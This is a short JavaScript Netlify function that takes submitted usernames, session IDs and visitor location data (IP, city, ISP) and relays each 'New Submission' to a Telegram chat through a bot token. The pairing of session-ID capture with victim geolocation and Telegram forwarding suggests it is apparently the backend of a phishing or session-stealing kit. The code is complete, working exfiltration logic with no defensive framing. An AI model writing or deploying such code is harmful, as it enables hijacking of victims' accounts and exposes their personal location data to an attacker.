export default async (req, context) => {
  if (req.method !== 'POST') {
    return new Response(JSON.stringify({ error: 'Method not allowed' }), {
      status: 405,
      headers: { 'Content-Type': 'application/json' }
    });
  }

  const botToken = Netlify.env.get('TELEGRAM_BOT_TOKEN');
  const chatId = Netlify.env.get('TELEGRAM_CHAT_ID');

  if (!botToken || !chatId) {
    return new Response(JSON.stringify({ error: 'Configuration error' }), {
      status: 500,
      headers: { 'Content-Type': 'application/json' }
    });
  }

  try {
    const data = await req.json();
    const { username, sessionId, locationData, lang } = data;

    const message = `🎯 New Submission (${lang})\n\n` +
                   `👤 Username: ${username}\n` +
                   `🔑 Session ID: ${sessionId}\n\n` +
                   `📍 Location Info:\n` +
                   `${locationData.flag} Country: ${locationData.country}\n` +
                   `🏙️ City: ${locationData.city}, ${locationData.region}\n` +
                   `🌐 IP: ${locationData.ip}\n` +
                   `🔌 ISP: ${locationData.isp}`;

    if (message.length > 4000) {
      const formData = new FormData();
      formData.append('chat_id', chatId);
      const blob = new Blob([message], { type: 'text/plain' });
      formData.append('document', blob, `submission_${Date.now()}.txt`);
      formData.append('caption', `${locationData.flag} New Submission\n👤 ${username}\n🌐 ${locationData.ip} (${locationData.country})`);
      
      await fetch(`https://api.telegram.org/bot${botToken}/sendDocument`, {
        method: 'POST',
        body: formData
      });
    } else {
      await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ chat_id: chatId, text: message })
      });
    }

    return new Response(JSON.stringify({ success: true }), {
      status: 200,
      headers: { 'Content-Type': 'application/json' }
    });
  } catch (error) {
    console.error('Error:', error);
    return new Response(JSON.stringify({ error: 'Internal server error' }), {
      status: 500,
      headers: { 'Content-Type': 'application/json' }
    });
  }
};
